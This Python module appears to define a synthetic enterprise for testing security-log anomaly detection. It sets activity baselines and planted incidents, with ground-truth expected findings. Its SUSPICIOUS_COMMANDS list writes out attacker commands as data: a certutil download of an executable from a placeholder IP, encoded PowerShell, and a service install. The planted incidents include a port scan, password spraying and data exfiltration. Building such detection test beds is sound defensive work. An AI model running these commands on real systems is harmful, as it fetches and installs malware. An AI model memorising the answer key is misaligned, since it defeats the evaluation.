"""The synthetic world: who and what exists, how it normally behaves, and the stories planted in it.

Everything here is fictional. Dates are fixed so that a run is repeatable and the stories land on known days.
"""

from __future__ import annotations

from dataclasses import dataclass, field
from datetime import datetime, timedelta

START = datetime(2026, 10, 5)  # a Monday
DEFAULT_WEEKS = 6

DEPARTMENTS = ["Finance", "HR", "Operations", "Sales", "Engineering", "Legal", "Marketing", "Support"]
ADMINS = [f"adm{n:02d}" for n in range(1, 6)]

# Relative hourly activity for a weekday; weekends use WEEKEND_HOURS. Index = hour of day.
WEEKDAY_HOURS = [1, 1, 1, 1, 1, 2, 4, 10, 30, 45, 50, 48, 35, 42, 48, 45, 38, 25, 12, 7, 5, 3, 2, 1]
WEEKEND_HOURS = [1, 1, 1, 1, 1, 1, 2, 3, 5, 7, 8, 8, 8, 8, 8, 7, 6, 5, 4, 3, 3, 2, 1, 1]


@dataclass(frozen=True)
class ActionMix:
    """An action a system's users perform: mean events per active user per day, and its object pool."""

    action: str
    type_id: str
    per_user: float
    object_type: str
    objects: tuple[str, ...]


@dataclass(frozen=True)
class SystemSpec:
    """A system (service) in the synthetic estate."""

    name: str
    feed: str
    generator: str
    hosts: tuple[str, ...]
    site: str
    departments: tuple[str, ...]
    pool_fraction: float          # fraction of eligible users who ever use the system
    weekday_active: float         # probability a pool member is active on a weekday
    weekend_active: float
    actions: tuple[ActionMix, ...] = field(default_factory=tuple)


def _objects(prefix: str, count: int) -> tuple[str, ...]:
    return tuple(f"{prefix} {n:02d}" for n in range(1, count + 1))


SYSTEMS: tuple[SystemSpec, ...] = (
    SystemSpec(
        name="Reporting", feed="FEED-APPS", generator="reporting-web", hosts=("rpt-app-01", "rpt-app-02"),
        site="London", departments=tuple(DEPARTMENTS), pool_fraction=0.26, weekday_active=0.33,
        weekend_active=0.03,
        actions=(
            ActionMix("View", "ViewDashboard", 5.0, "Document", _objects("Dashboard", 20)),
            ActionMix("Search", "SearchReports", 1.5, "Criteria", ("report-search",)),
            ActionMix("Export", "ExportReport", 0.3, "Object", _objects("Report", 30)),
        )),
    SystemSpec(
        name="Payroll", feed="FEED-APPS", generator="payroll-api", hosts=("pay-app-01",),
        site="London", departments=("Finance", "HR"), pool_fraction=0.55, weekday_active=0.3,
        weekend_active=0.01,
        actions=(
            ActionMix("View", "ViewPayslip", 3.0, "Document", _objects("Payslip batch", 12)),
            ActionMix("Create", "CreatePayment", 1.0, "Object", _objects("Payment run", 8)),
            ActionMix("Export", "ExportPayroll", 0.2, "Object", _objects("Payroll extract", 6)),
        )),
    SystemSpec(
        name="HR Portal", feed="FEED-APPS", generator="hr-portal", hosts=("hr-web-01",),
        site="Leeds", departments=tuple(DEPARTMENTS), pool_fraction=0.35, weekday_active=0.15,
        weekend_active=0.02,
        actions=(
            ActionMix("View", "ViewRecord", 3.0, "Document", _objects("Personnel record set", 25)),
            ActionMix("Search", "SearchPeople", 1.0, "Criteria", ("people-search",)),
        )),
    SystemSpec(
        name="Document Store", feed="FEED-APPS", generator="docstore", hosts=("doc-app-01", "doc-app-02"),
        site="Leeds", departments=tuple(DEPARTMENTS), pool_fraction=0.65, weekday_active=0.25,
        weekend_active=0.02,
        actions=(
            ActionMix("View", "OpenDocument", 4.0, "Document", _objects("Folder", 40)),
            ActionMix("Create", "SaveDocument", 1.0, "Document", _objects("Folder", 40)),
            ActionMix("Export", "DownloadDocument", 0.4, "Document", _objects("Folder", 40)),
        )),
    SystemSpec(
        name="Ticketing", feed="FEED-APPS", generator="ticketing", hosts=("tkt-app-01",),
        site="Manchester", departments=("Support", "Engineering", "Operations"), pool_fraction=0.8,
        weekday_active=0.6, weekend_active=0.08,
        actions=(
            ActionMix("View", "TicketView", 4.0, "Object", _objects("Queue", 10)),
            ActionMix("Create", "TicketCreate", 1.5, "Object", _objects("Queue", 10)),
        )),
)

IDENTITY = SystemSpec(
    name="Identity", feed="FEED-IDP", generator="idp", hosts=("idp-01", "idp-02"), site="Manchester",
    departments=tuple(DEPARTMENTS), pool_fraction=1.0, weekday_active=0.0, weekend_active=0.0,
    actions=(ActionMix("Authenticate", "Logon", 1.0, "Object", ()),))

# --- Network and endpoint estate (the cyber-security view) -------------------------------------------------------
# Workstations talk to a small set of servers on well-known ports. A scan is a workstation touching many ports or
# many hosts, which is invisible as a volume change but obvious as a distinct count per source.

WORKSTATIONS = tuple(f"wks-{n:04d}" for n in range(401, 431))             # 30 workstations
SERVERS = {                                                                # host -> (system, ports normally used)
    "srv-fin-01": ("Payroll", (443, 1433)),
    "srv-file-01": ("Document Store", (445, 443)),
    "srv-web-01": ("Reporting", (443, 8443)),
    "srv-hr-01": ("HR Portal", (443,)),
    "srv-tkt-01": ("Ticketing", (443, 8080)),
    "srv-dc-01": ("Identity", (389, 636, 88, 445)),
}
SUBNET_HOSTS = tuple(f"10.30.0.{n}" for n in range(10, 60))                # a /24 a scanner can sweep
FIREWALL = SystemSpec(
    name="Firewall", feed="FEED-NET", generator="perimeter-fw", hosts=("fw-edge-01",), site="Manchester",
    departments=("IT",), pool_fraction=0.0, weekday_active=0.0, weekend_active=0.0, actions=())
ENDPOINT = SystemSpec(
    name="Endpoint Protection", feed="FEED-NET", generator="edr-agent", hosts=("edr-collector-01",),
    site="Manchester", departments=("IT",), pool_fraction=0.0, weekday_active=0.0, weekend_active=0.0, actions=())
# OS-level audit (process execution, service installs) is its own system, so server activity does not mix a second
# feed into the business systems the servers host.
OS_AUDIT = SystemSpec(
    name="Server OS Audit", feed="FEED-NET", generator="os-audit", hosts=tuple(SERVERS), site="Manchester",
    departments=("IT",), pool_fraction=0.0, weekday_active=0.0, weekend_active=0.0, actions=())
EXTERNAL_IP = "203.0.113.77"                                               # documentation range: never real
EXFIL_IP = "203.0.113.200"                                                 # a different address: separate infrastructure

# Commands ordinary administration uses on servers, and ones that almost never appear.
ROUTINE_COMMANDS = ("ping", "ipconfig", "nslookup", "tasklist", "systeminfo")
SUSPICIOUS_COMMANDS = (("whoami", "/all"), ("net", "user /domain"), ("certutil", "-urlcache -f http://203.0.113.77/a.exe"),
                       ("powershell", "-enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"), ("sc", "create updsvc binPath= C:\\\\Temp\\\\a.exe"))

# Applications that appear for the first time late in the data (the "New systems" story). They send on the existing
# application feed, as a newly onboarded system would.
EXPENSES = SystemSpec(
    name="Expenses", feed="FEED-APPS", generator="expenses-web", hosts=("exp-app-01",), site="London",
    departments=tuple(DEPARTMENTS), pool_fraction=0.5, weekday_active=0.25, weekend_active=0.01,
    actions=(
        ActionMix("View", "ViewClaim", 3.0, "Document", _objects("Claim batch", 15)),
        ActionMix("Create", "SubmitClaim", 1.0, "Object", _objects("Claim type", 6)),
        ActionMix("Update", "ApproveClaim", 0.4, "Object", _objects("Claim type", 6)),
        ActionMix("Export", "ExportClaims", 0.2, "Object", _objects("Claim report", 5)),
    ))
BADGE_READER = SystemSpec(
    name="Badge Reader", feed="FEED-NET", generator="badge-gw", hosts=("badge-gw-01",), site="Manchester",
    departments=("IT",), pool_fraction=0.0, weekday_active=0.0, weekend_active=0.0, actions=())

FEED_DELAY_MEDIAN_S = {"FEED-APPS": 40.0, "FEED-IDP": 20.0, "FEED-NET": 30.0}


@dataclass(frozen=True)
class Story:
    """A planted anomaly, with the ground truth the evaluation checks the trawler and the AI against."""

    key: str
    title: str
    start: datetime
    end: datetime
    truth: str
    expected_finding: dict[str, str]
    related: tuple[str, ...] = ()


def week_day(week: int, weekday: int, hour: int = 0, minute: int = 0) -> datetime:
    """Datetime for ``weekday`` (0 = Monday) of 0-based ``week`` relative to START."""
    return START + timedelta(weeks=week, days=weekday, hours=hour, minutes=minute)


def stories(weeks: int = DEFAULT_WEEKS) -> list[Story]:
    """The planted stories. All of them land in the final two weeks so there is a clean baseline first."""
    last = weeks - 1
    return [
        Story(
            key="reporting_spike",
            title="Reporting distinct users ~10x after a configuration change",
            start=week_day(last, 1, 8), end=week_day(last, 1, 18),
            truth=("At 07:40 on the Tuesday adm03 updated the Reporting 'homepage-dashboard' configuration to "
                   "embed the Sales KPI dashboard on the intranet home page. Almost every user who opened the "
                   "intranet loaded it. A routine, benign rollout - but nobody had announced it."),
            expected_finding={"entity_dim": "system", "entity": "Reporting", "action": "View",
                              "measure": "distinct_user"}, related=('Reporting', 'rpt-app-01', 'rpt-app-02', 'adm03')),
        Story(
            key="feed_outage",
            title="Identity feed silent for six hours",
            start=week_day(last, 3, 6), end=week_day(last, 3, 12),
            truth=("The FEED-IDP forwarder stopped between 06:00 and 12:00 on the Thursday; no Authenticate "
                   "events were received. Logons still happened - we simply could not see them."),
            expected_finding={"entity_dim": "feed", "entity": "FEED-IDP", "action": "*", "measure": "count"}, related=('FEED-IDP', 'Identity', 'idp-01', 'idp-02')),
        Story(
            key="slow_exfil",
            title="One user's exports from Document Store drift upwards",
            start=week_day(weeks - 3, 0), end=week_day(last, 6, 23),
            truth=("u0117 (Sales) has been exporting slowly more Document Store folders each day for three "
                   "weeks, including folders their peers never touch. Not a spike - a drift."),
            expected_finding={"entity_dim": "user", "entity": "u0117", "action": "Export", "measure": "count"}, related=('u0117',)),
        Story(
            key="new_event_type",
            title="A never-before-seen event type appears on Payroll",
            start=week_day(last, 2, 14), end=week_day(last, 2, 16),
            truth=("A Payroll release on the Wednesday afternoon started emitting a new 'BulkAmendPayment' "
                   "event type. New schema usage from a source, not user behaviour."),
            expected_finding={"entity_dim": "system", "entity": "Payroll", "action": "Update",
                              "measure": "new_value"}, related=('Payroll', 'pay-app-01')),
        Story(
            key="late_feed",
            title="Application feed receipt latency jumps",
            start=week_day(last, 4, 10), end=week_day(last, 4, 14),
            truth=("FEED-APPS events took ~45 minutes to arrive between 10:00 and 14:00 on the Friday because "
                   "a proxy queue backed up. Activity was normal; visibility was delayed."),
            expected_finding={"entity_dim": "feed", "entity": "FEED-APPS", "action": "*",
                              "measure": "receipt_delay"}, related=('FEED-APPS',)),
        Story(
            key="night_exports",
            title="One user bulk-exports restricted folders in the middle of the night",
            start=week_day(last, 5, 2, 10), end=week_day(last, 5, 3, 40),
            truth=("u0117 (Sales) exported 28 restricted Document Store folders between 02:10 and 03:40 on the "
                   "Saturday. They have never worked at that hour, no peer exports these folders, and nothing was "
                   "announced. Concerning: possible account misuse or data exfiltration."),
            expected_finding={"entity_dim": "user", "entity": "u0117", "action": "Export", "measure": "count"},
            related=('u0117',)),
        Story(
            key="scan_and_pivot",
            title="Port scan from a workstation, then a successful logon and suspicious OS activity on a finance server",
            start=week_day(last, 3, 21, 40), end=week_day(last, 3, 22, 40),
            truth=("On the Thursday evening wks-0412 probed about 600 ports on srv-fin-01 (mostly denied by the "
                   "firewall) and swept port 445 across 40 hosts in 10.30.0.0/24. At 22:06 svc-backup failed to log "
                   "on three times to srv-fin-01 from wks-0412 and then succeeded, elevated privilege, ran whoami, "
                   "net user, certutil and an encoded powershell command, installed a service and sent 4 GB to "
                   "203.0.113.77. An IDS alert reached the log 20 minutes late. This is a compromise, not routine."),
            expected_finding={"entity_dim": "host", "entity": "wks-0412", "action": "Network",
                              "measure": "distinct_port"},
            related=("wks-0412", "srv-fin-01", "svc-backup", "203.0.113.77")),
        Story(
            key="password_spray",
            title="Password spraying against many accounts, then one success from somewhere new",
            start=week_day(last, 2, 3, 0), end=week_day(last, 2, 3, 30),
            truth=("203.0.113.77 tried a few passwords against 25 accounts between 03:00 and 03:15 on the "
                   "Wednesday, almost all failing. One account, u0233, then logged on successfully from that address - "
                   "an address never seen for them - and exported documents. Spraying followed by a success is an "
                   "account compromise."),
            expected_finding={"entity_dim": "user", "entity": "u0233", "action": "Authenticate", "measure": "count"},
            related=("u0233", "203.0.113.77")),
        Story(
            key="search_gone_quiet",
            title="HR Portal stops sending Search events while its other events carry on",
            start=week_day(last, 2, 14), end=week_day(last, 6, 24),
            truth=("From 14:00 on the Wednesday HR Portal sent no Search events at all, though it normally sends about "
                   "100 a day. View and Update events continued as normal, so the system and its feed look healthy: a "
                   "release removed search logging. We cannot see searches, not nobody searching."),
            expected_finding={"entity_dim": "system", "entity": "HR Portal", "action": "Search", "measure": "count"},
            related=("HR Portal",)),
        Story(
            key="export_collapsed",
            title="Payroll Export events fall to a tenth of normal",
            start=week_day(last, 3, 0), end=week_day(last, 6, 24),
            truth=("From the Thursday Payroll sends about one Export event in ten of its usual volume while View and "
                   "Create are normal. A logging change is dropping most export records."),
            expected_finding={"entity_dim": "system", "entity": "Payroll", "action": "Export", "measure": "count"},
            related=("Payroll",)),
        Story(
            key="new_systems",
            title="Two applications appear for the first time",
            start=week_day(last - 1, 4, 9), end=week_day(last, 6, 24),
            truth=("Expenses started sending events on the Friday of the week before last: View, Create, Update and "
                   "Export from many users, a normal application going live. Badge Reader started on the Monday of the "
                   "last week and sends only Authenticate events from a single device: a thin integration still being "
                   "set up."),
            expected_finding={"entity_dim": "system", "entity": "Expenses", "action": "*", "measure": "new_system"},
            related=("Expenses", "Badge Reader")),
    ]
